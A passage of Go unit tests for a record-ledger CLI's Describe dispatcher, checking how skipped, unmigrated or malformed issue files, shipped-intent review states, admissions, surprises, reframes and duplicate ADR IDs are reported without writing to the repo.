		"---\nid: itd-4\nslug: done\nspec_id: spc-1\nkind: standalone\nimpact: additive\nheld: \"forged by hand\"\n---\n\n# D\n")
	write(t, repo, ".abcd/development/specs/closed/spc-1-done.md",
		"---\nid: spc-1\nslug: done\nintent: itd-4\n---\n# done\n")
	d, err := Describe(repo, "itd-4")
	if err != nil {
		t.Fatal(err)
	}
	if len(d.NextMoves) == 0 {
		t.Fatal("no next moves rendered")
	}
	first := d.NextMoves[0]
	for _, want := range []string{"held", "shipped", "no verb can hold", "record_provenance"} {
		if !strings.Contains(first, want) {
			t.Errorf("the row must say the key is on a record no verb can hold and name the rule, carrying %q: %v", want, d.NextMoves)
		}
	}
	if strings.Contains(first, "abcd intent unhold itd-4") {
		t.Errorf("the row must not hand the reader the unhold remedy, which refuses there: %v", d.NextMoves)
	}
}

// TestDescribeSkippedIssueNamesTheFileAndTheReason: a record whose file IS in
// the ledger but that the reader skipped (here an unknown property) is not "not
// found". The answer names the file and the skip reason — the same reason
// `abcd capture list` prints beside it, which carries the remedy where the
// reader has one — and writes nothing (iss-2609240200426413).
func TestDescribeSkippedIssueNamesTheFileAndTheReason(t *testing.T) {
	repo := t.TempDir()
	res, err := capture.Capture(capture.CaptureRequest{
		RepoRoot: repo, Text: "a record the reader will skip", Severity: capture.SeverityMinor,
		Category: "observation", Source: "user-observation", FoundDuring: "t", Slug: "skipped-one", Remedy: "a remedy this test does not read",
	})
	if err != nil {
		t.Fatal(err)
	}
	abs := res.Path
	if !filepath.IsAbs(abs) {
		abs = filepath.Join(repo, abs)
	}
	raw, err := os.ReadFile(abs)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(abs, []byte(strings.Replace(string(raw), "schema_version: 1\n", "schema_version: 1\nstray_key: x\n", 1)), 0o644); err != nil {
		t.Fatal(err)
	}
	list, err := capture.List(capture.ListRequest{RepoRoot: repo, State: capture.StateAll})
	if err != nil {
		t.Fatal(err)
	}
	if len(list.Skipped) != 1 {
		t.Fatalf("fixture must leave exactly one skipped record, got %+v", list.Skipped)
	}
	sk := list.Skipped[0]
	before := treeSnapshot(t, repo)

	_, err = Describe(repo, res.ID)
	if err == nil {
		t.Fatalf("Describe of a skipped record must fault")
	}
	msg := err.Error()
	if strings.Contains(msg, "not found") {
		t.Fatalf("a record whose file is present must not read as not found: %v", err)
	}
	for _, want := range []string{res.ID, sk.Path, sk.Error} {
		if !strings.Contains(msg, want) {
			t.Fatalf("fault must carry %q, got: %v", want, err)
		}
	}
	if !errors.Is(err, ErrSkippedRecord) {
		t.Fatalf("fault must wrap ErrSkippedRecord, got: %v", err)
	}
	assertZeroWrites(t, repo, before)

	// A DIFFERENT id is still not found: the match is on the file's own id, not
	// on "some record was skipped".
	if _, err := Describe(repo, "iss-1"); err == nil || !strings.Contains(err.Error(), "not found") {
		t.Fatalf("an absent id beside a skipped record must still be not found, got: %v", err)
	}
}

// TestDescribeUnmigratedIssueNamesTheMigrateRemedy: the case the finding was
// raised on. A record still carrying the retired `promoted_to` key is skipped
// by the reader, and `abcd <iss-N>` answers with the file and the remedy the
// ledger's other surfaces print — `abcd capture migrate --apply` — never "not
// found" (iss-2609240200426413).
func TestDescribeUnmigratedIssueNamesTheMigrateRemedy(t *testing.T) {
	repo := t.TempDir()
	res, err := capture.Capture(capture.CaptureRequest{
		RepoRoot: repo, Text: "a record from before the rename", Severity: capture.SeverityMinor,
		Category: "observation", Source: "user-observation", FoundDuring: "t", Slug: "unmigrated", Remedy: "a remedy this test does not read",
	})
	if err != nil {
		t.Fatal(err)
	}
	abs := res.Path
	if !filepath.IsAbs(abs) {
		abs = filepath.Join(repo, abs)
	}
	raw, err := os.ReadFile(abs)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(abs, []byte(strings.Replace(string(raw), "schema_version: 1\n", "schema_version: 1\npromoted_to: \"itd-1\"\n", 1)), 0o644); err != nil {
		t.Fatal(err)
	}
	before := treeSnapshot(t, repo)

	_, err = Describe(repo, res.ID)
	if err == nil {
		t.Fatalf("Describe of an unmigrated record must fault")
	}
	if !errors.Is(err, ErrSkippedRecord) {
		t.Fatalf("fault must wrap ErrSkippedRecord, got: %v", err)
	}
	msg := err.Error()
	if strings.Contains(msg, "not found") {
		t.Fatalf("an unmigrated record must not read as not found: %v", err)
	}
	for _, want := range []string{res.ID, filepath.Base(abs), `"promoted_to"`, issueschema.MigrateHint} {
		if !strings.Contains(msg, want) {
			t.Fatalf("fault must carry %q, got: %v", want, err)
		}
	}
	assertZeroWrites(t, repo, before)
}

// TestDescribeSkippedIssueMatchesTheRosterByNumber: the skipped roster is
// matched the way the reader admitted each file — on the leading digit run after
// `iss-` in the file's base name, compared by number — so a record whose
// FILENAME is malformed, the one class the roster exists to report, is named
// with its reason, and a sibling whose number merely begins with the asked id
// is never taken for it (iss-2609240200426413).
func TestDescribeSkippedIssueMatchesTheRosterByNumber(t *testing.T) {
	// captureAndRename captures one record and moves its file to newBase in the
	// same status folder, returning the repo, the captured id and its number.
	captureAndRename := func(t *testing.T, newBase func(num string) string) (repo, id, num string) {
		t.Helper()
		repo = t.TempDir()
		res, err := capture.Capture(capture.CaptureRequest{
			RepoRoot: repo, Text: "a record whose file the reader will skip", Severity: capture.SeverityMinor,
			Category: "observation", Source: "user-observation", FoundDuring: "t", Slug: "renamed", Remedy: "a remedy this test does not read",
		})
		if err != nil {
			t.Fatal(err)
		}
		abs := res.Path
		if !filepath.IsAbs(abs) {
			abs = filepath.Join(repo, abs)
		}
		num = strings.TrimPrefix(res.ID, "iss-")
		if err := os.Rename(abs, filepath.Join(filepath.Dir(abs), newBase(num))); err != nil {
			t.Fatal(err)
		}
		return repo, res.ID, num
	}
	onlySkipped := func(t *testing.T, repo string) capture.SkipRecord {
		t.Helper()
		list, err := capture.List(capture.ListRequest{RepoRoot: repo, State: capture.StateAll})
		if err != nil {
			t.Fatal(err)
		}
		if len(list.Skipped) != 1 {
			t.Fatalf("fixture must leave exactly one skipped record, got %+v", list.Skipped)
		}
		return list.Skipped[0]
	}

	t.Run("a malformed filename is named with its reason", func(t *testing.T) {
		repo, id, num := captureAndRename(t, func(num string) string { return "iss-" + num + "-Bad_Slug.md" })
		sk := onlySkipped(t, repo)
		if filepath.Base(sk.Path) != "iss-"+num+"-Bad_Slug.md" {
			t.Fatalf("fixture must skip the malformed file, got %+v", sk)
		}
		before := treeSnapshot(t, repo)
		_, err := Describe(repo, id)
		if err == nil {
			t.Fatalf("Describe of a record with a malformed filename must fault")
		}
		if strings.Contains(err.Error(), "not found") {
			t.Fatalf("a record whose file is present must not read as not found: %v", err)
		}
		for _, want := range []string{id, sk.Path, sk.Error} {
			if !strings.Contains(err.Error(), want) {
				t.Fatalf("fault must carry %q, got: %v", want, err)
			}
		}
		if !errors.Is(err, ErrSkippedRecord) {
			t.Fatalf("fault must wrap ErrSkippedRecord, got: %v", err)
		}
		assertZeroWrites(t, repo, before)
	})

	t.Run("a sibling whose number begins with the id is not the id", func(t *testing.T) {
		// iss-<N>0-renamed.md holds the text of iss-<N>, so the reader skips it on
		// the filename/frontmatter id disagreement. Its PATH contains "iss-<N>",
		// so a substring match would answer for iss-<N> with a file that is not it.
		repo, id, num := captureAndRename(t, func(num string) string { return "iss-" + num + "0-renamed.md" })
		sk := onlySkipped(t, repo)
		if _, err := Describe(repo, id); err == nil || !strings.Contains(err.Error(), "not found") || errors.Is(err, ErrSkippedRecord) {
			t.Fatalf("iss-%s has no file; a sibling iss-%s0 must not answer for it, got: %v", num, num, err)
		}
		_, err := Describe(repo, "iss-"+num+"0")
		if err == nil || !errors.Is(err, ErrSkippedRecord) || !strings.Contains(err.Error(), sk.Path) {
			t.Fatalf("the sibling's own id must be named with its file, got: %v", err)
		}
	})
}

// shippedIntentWithNotes is a shipped intent whose Audit Notes hold notes.
func shippedIntentWithNotes(id, notes string) string {
	return "---\nid: " + id + "\nslug: done\nspec_id: spc-3\nkind: standalone\nimpact: additive\n---\n\n# D\n\n" +
		"## Acceptance Criteria\n\n- ok\n\n## Audit Notes\n\n" + notes + "\n"
}

// TestDescribeShippedIntentReviewMoves: the dispatcher's next move for a shipped
// intent reads the review marker through the intent store's one reader
// (spc-2609202112205096 piece 3) in place of a flat "none".
func TestDescribeShippedIntentReviewMoves(t *testing.T) {
	cases := []struct {
		name, notes string
		want, never []string
	}{
		{
			name:  "owed names the receipt and the re-emit",
			notes: "<!-- abcd-review: OWED receipt=rcp-0000000000a1 -->\nFidelity review OWED (receipt rcp-0000000000a1).",
			want:  []string{"fidelity review owed", "rcp-0000000000a1", "`abcd intent audit itd-4`"},
			never: []string{"none"},
		},
		{
			name:  "no marker is owed and the re-emit mints the receipt",
			notes: "_Empty. Populated by intent-auditor when intent moves to shipped/._",
			want:  []string{"fidelity review owed", "no receipt", "mints", "`abcd intent audit itd-4`"},
		},
		{
			// No marker, but the section names the criteria and gives a
			// verdict on them (intent.HandAudited, iss-2610241431221889).
			name: "a hand-written audit owes nothing and claims no receipt",
			notes: "Audited by hand on 2026-07-01 against the merged code: criteria 1 and 2\n" +
				"are MET, and criterion 3 is NOT_MET because the refusal names no tag.",
			want:  []string{"none", "audited by hand"},
			never: []string{"owed", "ingested", "receipt", "intent audit itd-4"},
		},
		{
			name:  "ingested owes nothing",
			notes: "<!-- abcd-review: INGESTED receipt=rcp-0000000000b2 -->\nFidelity review — receipt rcp-0000000000b2.",
			want:  []string{"none", "ingested", "rcp-0000000000b2"},
			never: []string{"owed", "intent audit itd-4"},
		},
		{
			name: "dead-lettered is unreviewed with its reason, not owed",
			notes: "<!-- abcd-review: DEAD_LETTER receipt=rcp-0000000000c3 -->\n" +
				"Fidelity review DEAD_LETTER (receipt rcp-0000000000c3): criterion ac-9 is unknown. " +
				"Raw payload retained at .abcd/.work.local/reviews/rcp-0000000000c3.deadletter.json. All criteria recorded INCONCLUSIVE.",
			want:  []string{"dead-lettered", "unreviewed", "rcp-0000000000c3", "criterion ac-9 is unknown"},
			never: []string{"owed", ".work.local"},
		},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			repo := t.TempDir()
			intentFixture(t, repo, "shipped", "itd-4", "done", shippedIntentWithNotes("itd-4", c.notes))
			before := treeSnapshot(t, repo)
			d, err := Describe(repo, "itd-4")
			if err != nil {
				t.Fatal(err)
			}
			moves := strings.Join(d.NextMoves, "\n")
			for _, w := range c.want {
				if !strings.Contains(moves, w) {
					t.Errorf("next move lacks %q:\n%s", w, moves)
				}
			}
			for _, n := range c.never {
				if strings.Contains(moves, n) {
					t.Errorf("next move carries %q:\n%s", n, moves)
				}
			}
			assertZeroWrites(t, repo, before)
		})
	}
}

// TestReEmitCommandIsARecommendedVerb ties the intent store's re-emit command to
// the closed verb list the live-tree anti-drift test walks, so the move the
// dispatcher passes through cannot name a verb the tree does not hold.
func TestReEmitCommandIsARecommendedVerb(t *testing.T) {
	cmd := intent.ReEmitCommand("itd-4")
	var found bool
	for _, p := range RecommendedVerbPaths() {
		if cmd == "abcd "+p+" itd-4" {
			found = true
		}
	}
	if !found {
		t.Fatalf("%q is not built from a recommended verb path %v", cmd, RecommendedVerbPaths())
	}
}

// The ledger families spc-2609020626040342 adds to the dispatcher: admissions
// and surprises, with rfm admitted by the same edit and described by the reframe
// spec (spc-2609020626048705); the reading families stay outside it.
func TestIDReAdmitsTheThreeNewFamilies(t *testing.T) {
	for _, id := range []string{"adm-1", "srp-2609251200001234", "rfm-3"} {
		if !IDRe.MatchString(id) {
			t.Errorf("IDRe refuses %s", id)
		}
	}
}

func TestIDReStillRefusesTheReadingFamilies(t *testing.T) {
	for _, id := range []string{"rdi-1", "dsp-1", "rdg-1", "adm-", "ADM-1", "srp-1-slug"} {
		if IDRe.MatchString(id) {
			t.Errorf("IDRe admits %s, which stays outside the dispatcher", id)
		}
	}
}

// admissionLedger lays out a widening item, its accepted disposition and one
// admission joining them, and returns the repo root.
func admissionLedger(t *testing.T) string {
	t.Helper()
	repo := t.TempDir()
	ledger := filepath.FromSlash(capture.LedgerRelPath)
	write(t, repo, filepath.Join(ledger, "readings", "rdg-7", "rdi-11.md"),
		"---\nschema_version: 1\nid: \"rdi-11\"\nrun: \"rdg-7\"\nposition: \"widening\"\n---\n")
	write(t, repo, filepath.Join(ledger, "dispositions", "rdi-11", "dsp-21.md"),
		"---\nschema_version: 1\nid: \"dsp-21\"\nitem: \"rdi-11\"\nstate: \"accepted\"\ndisposition_grounds: \"the frame is engaged\"\n---\n")
	write(t, repo, filepath.Join(ledger, "admissions", "rdg-7", "adm-31.md"),
		"---\nschema_version: 1\nid: \"adm-31\"\nrun: \"rdg-7\"\nproposal: \"rdi-11\"\ngrounds: \"the frame is engaged\"\n---\n")
	return repo
}

// ac-8: `abcd adm-N` reports the record and the records it joins to — the run,
// the proposal and its path, and the standing disposition — and emits no next
// move. It writes nothing.
func TestDescribeAdmission(t *testing.T) {
	repo := admissionLedger(t)
	before := treeSnapshot(t, repo)
	d, err := Describe(repo, "adm-31")
	if err != nil {
		t.Fatalf("Describe(adm-31): %v", err)
	}
	if d.Family != "admission" || d.Status != "admitted" || d.Title != "the frame is engaged" {
		t.Fatalf("description = %+v", d)
	}
	if want := filepath.ToSlash(filepath.Join(capture.LedgerRelPath, "admissions", "rdg-7", "adm-31.md")); d.Path != want {
		t.Errorf("path = %q, want %q", d.Path, want)
	}
	for k, want := range map[string]string{
		"run": "rdg-7", "proposal": "rdi-11", "disposition": "dsp-21",
		"proposal_path": filepath.ToSlash(filepath.Join(capture.LedgerRelPath, "readings", "rdg-7", "rdi-11.md")),
	} {
		if d.Links[k] != want {
			t.Errorf("links[%s] = %q, want %q", k, d.Links[k], want)
		}
	}
	if len(d.NextMoves) != 0 {
		t.Errorf("an admission emits no next move; got %v", d.NextMoves)
	}
	if _, err := Describe(repo, "adm-99"); err == nil || !strings.Contains(err.Error(), "adm-99") {
		t.Errorf("an absent admission must fault naming it; got %v", err)
	}
	assertZeroWrites(t, repo, before)
}

// ac-8's surprise half: `abcd srp-N` reports the surprise, its body as the
// title, and the occasion it joins to.
func TestDescribeSurprise(t *testing.T) {
	repo := admissionLedger(t)
	write(t, repo, filepath.Join(filepath.FromSlash(capture.LedgerRelPath), "surprises", "srp-41.md"),
		"---\nschema_version: 1\nid: \"srp-41\"\noccasioned_by: \"adm-31\"\n---\n\nthe proposal nobody expected ranked first\n")
	before := treeSnapshot(t, repo)
	d, err := Describe(repo, "srp-41")
	if err != nil {
		t.Fatalf("Describe(srp-41): %v", err)
	}
	if d.Family != "surprise" || d.Status != "recorded" || d.Title != "the proposal nobody expected ranked first" {
		t.Fatalf("description = %+v", d)
	}
	if d.Links["occasioned_by"] != "adm-31" ||
		d.Links["occasion_path"] != filepath.ToSlash(filepath.Join(capture.LedgerRelPath, "admissions", "rdg-7", "adm-31.md")) {
		t.Errorf("links = %v", d.Links)
	}
	if len(d.NextMoves) != 0 {
		t.Errorf("a surprise emits no next move; got %v", d.NextMoves)
	}
	if _, err := Describe(repo, "srp-99"); err == nil || !strings.Contains(err.Error(), "srp-99") {
		t.Errorf("an absent surprise must fault naming it; got %v", err)
	}
	assertZeroWrites(t, repo, before)
}

// ac-5 (spc-2609020626048705): `abcd rfm-N` reports the occasion, the
// fingerprints and which surfaces moved. An open record says so and names the
// verb that completes it; a complete one emits no next move. It writes nothing.
func TestDescribeReframeReportsOccasionAndFingerprints(t *testing.T) {
	repo := admissionLedger(t)
	const (
		a = "ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb"
		b = "3e23e8160039594a33894f6564e1b1348bbd7a0088d42c4acb73eeaed59c009d"
		c = "2e7d2c03a9507ae265ecf5b5356885a53393a2029d241394997265a1a25aefc6"
		d = "18ac3e7343f016890c510e93f935261169d9e3f565436429830faf0934f4f8e4"
	)
	dir := filepath.Join(filepath.FromSlash(capture.LedgerRelPath), "reframes")
	head := "---\nschema_version: 1\nid: rfm-51\noccasioned_by: rdi-11\nconstrual_before: " + a +
		"\nglossary_before: " + b + "\nscope_before: " + c + "\ngrounds: the reading sent us back to the frame\n"
	write(t, repo, filepath.Join(dir, "rfm-51.md"),
		head+"construal_after: "+d+"\nglossary_after: "+b+"\nscope_after: "+c+"\nchanged: [\"construal\"]\n---\n\n")
	write(t, repo, filepath.Join(dir, "rfm-52.md"), strings.Replace(head, "rfm-51", "rfm-52", 1)+"---\n\n")
	before := treeSnapshot(t, repo)

	done, err := Describe(repo, "rfm-51")
	if err != nil {
		t.Fatalf("Describe(rfm-51): %v", err)
	}
	if done.Family != "reframe" || done.Status != "complete" || done.Title != "reframe occasioned by rdi-11" {
		t.Fatalf("description = %+v", done)
	}
	want := map[string]string{
		"occasioned_by": "rdi-11", "occasion_path": filepath.ToSlash(filepath.Join(capture.LedgerRelPath, "readings", "rdg-7", "rdi-11.md")),
		"construal_before": a, "glossary_before": b, "scope_before": c,
		"construal_after": d, "glossary_after": b, "scope_after": c, "changed": "construal",
	}
	for k, v := range want {
		if done.Links[k] != v {
			t.Errorf("links[%s] = %q, want %q", k, done.Links[k], v)
		}
	}
	if len(done.NextMoves) != 0 {
		t.Errorf("a complete reframe emits no next move; got %v", done.NextMoves)
	}

	open, err := Describe(repo, "rfm-52")
	if err != nil {
		t.Fatalf("Describe(rfm-52): %v", err)
	}
	if open.Status != "open" || open.Links["construal_before"] != a {
		t.Fatalf("open description = %+v", open)
	}
	for _, k := range []string{"construal_after", "glossary_after", "scope_after", "changed"} {
		if _, ok := open.Links[k]; ok {
			t.Errorf("an open reframe links %s", k)
		}
	}
	if len(open.NextMoves) != 1 || !strings.Contains(open.NextMoves[0], "`abcd capture reframe --complete rfm-52`") {
		t.Errorf("open next moves = %v", open.NextMoves)
	}
	if _, err := Describe(repo, "rfm-99"); err == nil || !strings.Contains(err.Error(), "rfm-99") {
		t.Errorf("an absent reframe must fault naming it; got %v", err)
	}
	assertZeroWrites(t, repo, before)
}

// TestDescribeUnparseableIssueIsNotNotFound pins iss-263's own shape: an issue
// file whose frontmatter is broken (here, never closed) is present in a status
// folder, so `abcd iss-N` names the file and the parse error rather than
// answering "not found in the issue ledger".
func TestDescribeUnparseableIssueIsNotNotFound(t *testing.T) {
	repo := t.TempDir()
	res, err := capture.Capture(capture.CaptureRequest{
		RepoRoot: repo, Text: "a record whose frontmatter will break", Severity: capture.SeverityMinor,
		Category: "observation", Source: "user-observation", FoundDuring: "t", Slug: "broken-block", Remedy: "a remedy this test does not read",
	})
	if err != nil {
		t.Fatal(err)
	}
	abs := res.Path
	if !filepath.IsAbs(abs) {
		abs = filepath.Join(repo, abs)
	}
	raw, err := os.ReadFile(abs)
	if err != nil {
		t.Fatal(err)
	}
	// Drop the closing delimiter: the block is never terminated.
	head, body, ok := strings.Cut(string(raw), "\n---\n")
	if !ok {
		t.Fatalf("fixture has no closing delimiter: %q", raw)
	}
	if err := os.WriteFile(abs, []byte(head+"\n"+body), 0o644); err != nil {
		t.Fatal(err)
	}
	_, err = Describe(repo, res.ID)
	if err == nil || strings.Contains(err.Error(), "not found") || !errors.Is(err, ErrSkippedRecord) {
		t.Fatalf("an unparseable issue must fault as skipped, not as not found: %v", err)
	}
	if !strings.Contains(err.Error(), filepath.Base(abs)) || !strings.Contains(err.Error(), "not terminated") {
		t.Fatalf("the fault must name the file and the parse error: %v", err)
	}
}

// TestDescribeReadsAnEmptySupersededByAsNoSuccessor: record-lint's supersession
// gate reads an empty collection or an empty node in superseded_by as absent, so
// the dispatcher asks the same emptiness question and renders no successor link
// for it — one value, one answer (iss-2608301744300631). A populated value is
// still the link. The intent page reads the field the same way.
func TestDescribeReadsAnEmptySupersededByAsNoSuccessor(t *testing.T) {
	for _, tc := range []struct{ value, want string }{
		{"[]", ""}, {"{}", ""}, {"!!null", ""}, {"[ ]", ""}, {"~", ""}, {"adr-7", "adr-7"},
	} {
		t.Run(tc.value, func(t *testing.T) {
			repo := t.TempDir()
			write(t, repo, ".abcd/development/decisions/adrs/0040-three-verbs.md",
				"---\nid: adr-40\nstatus: accepted\nsuperseded_by: "+tc.value+"\n---\n\n# A decision\n")
			d, err := Describe(repo, "adr-40")
			if err != nil {
				t.Fatal(err)
			}
			if got := d.Links["superseded_by"]; got != tc.want {
				t.Fatalf("adr superseded_by link = %q, want %q", got, tc.want)
			}
			write(t, repo, ".abcd/development/intents/superseded/itd-5-old.md",
				"---\nid: itd-5\nslug: old\nspec_id: null\nkind: standalone\nsuperseded_by: "+tc.value+"\n---\n\n# O\n")
			d, err = Describe(repo, "itd-5")
			if err != nil {
				t.Fatal(err)
			}
			if got := d.Links["superseded_by"]; got != tc.want {
				t.Fatalf("intent superseded_by link = %q, want %q", got, tc.want)
			}
		})
	}
}

// TestDescribeADRRefusesTwoFilesClaimingOneID: `abcd adr-37` over two files
// that both answer to adr-37 refuses and names both, rather than rendering
// whichever sorts first — the accepted twin must not speak for the proposed
// decision (review-cfSettled finding 2).
func TestDescribeADRRefusesTwoFilesClaimingOneID(t *testing.T) {
	repo := t.TempDir()
	write(t, repo, ".abcd/development/decisions/adrs/0037-x.md",
		"---\nid: adr-37\nstatus: proposed\n---\n\n# The decision under review\n")
	write(t, repo, ".abcd/development/decisions/adrs/0037-a.md",
		"---\nid: adr-37\nstatus: accepted\n---\n\n# A twin\n")
	d, err := Describe(repo, "adr-37")
	if err == nil {
		t.Fatalf("Describe(adr-37) over two claimants rendered %+v, want a refusal", d)
	}
	for _, f := range []string{"0037-x.md", "0037-a.md"} {
		if !strings.Contains(err.Error(), f) {
			t.Errorf("the refusal must name %s: %v", f, err)
		}
	}
}

// TestAnIngestedReviewThatLeftACheckOwedNamesTheReRun: a shipped intent whose
// ingested review's verdict left a check owed (ruling DQ1c) is not done: its
// next move names the owed check, the issue that carries it, and the re-emit
// that rewrites the request for the re-run (iss-2610262033235782). An
// ingested review that left nothing owed still owes nothing.
func TestAnIngestedReviewThatLeftACheckOwedNamesTheReRun(t *testing.T) {
	reEmit := intent.ReEmitCommand("itd-10")
	owed := shippedReviewMove(intent.ReviewEntry{IntentID: "itd-10", State: intent.ReviewIngested, ReceiptID: "rcp-1",
		ReEmit: reEmit, AuditOwed: true, AuditOwedIssue: "iss-2609301200000001"})
	for _, want := range []string{"rcp-1", "check owed", "iss-2609301200000001", reEmit} {
		if !strings.Contains(owed, want) {
			t.Errorf("the move over an owed check lacks %q: %q", want, owed)
		}
	}
	if strings.HasPrefix(owed, "none") {
		t.Errorf("an owed check is not read as nothing to do: %q", owed)
	}
	uncarried := shippedReviewMove(intent.ReviewEntry{IntentID: "itd-10", State: intent.ReviewIngested, ReceiptID: "rcp-1",
		ReEmit: reEmit, AuditOwed: true})
	if !strings.Contains(uncarried, "no issue carries it") {
		t.Errorf("an owed check no issue carries says so: %q", uncarried)
	}
	if done := shippedReviewMove(intent.ReviewEntry{IntentID: "itd-10", State: intent.ReviewIngested, ReceiptID: "rcp-1"}); !strings.HasPrefix(done, "none") {
		t.Errorf("an ingested review that left nothing owed owes nothing: %q", done)
	}
}
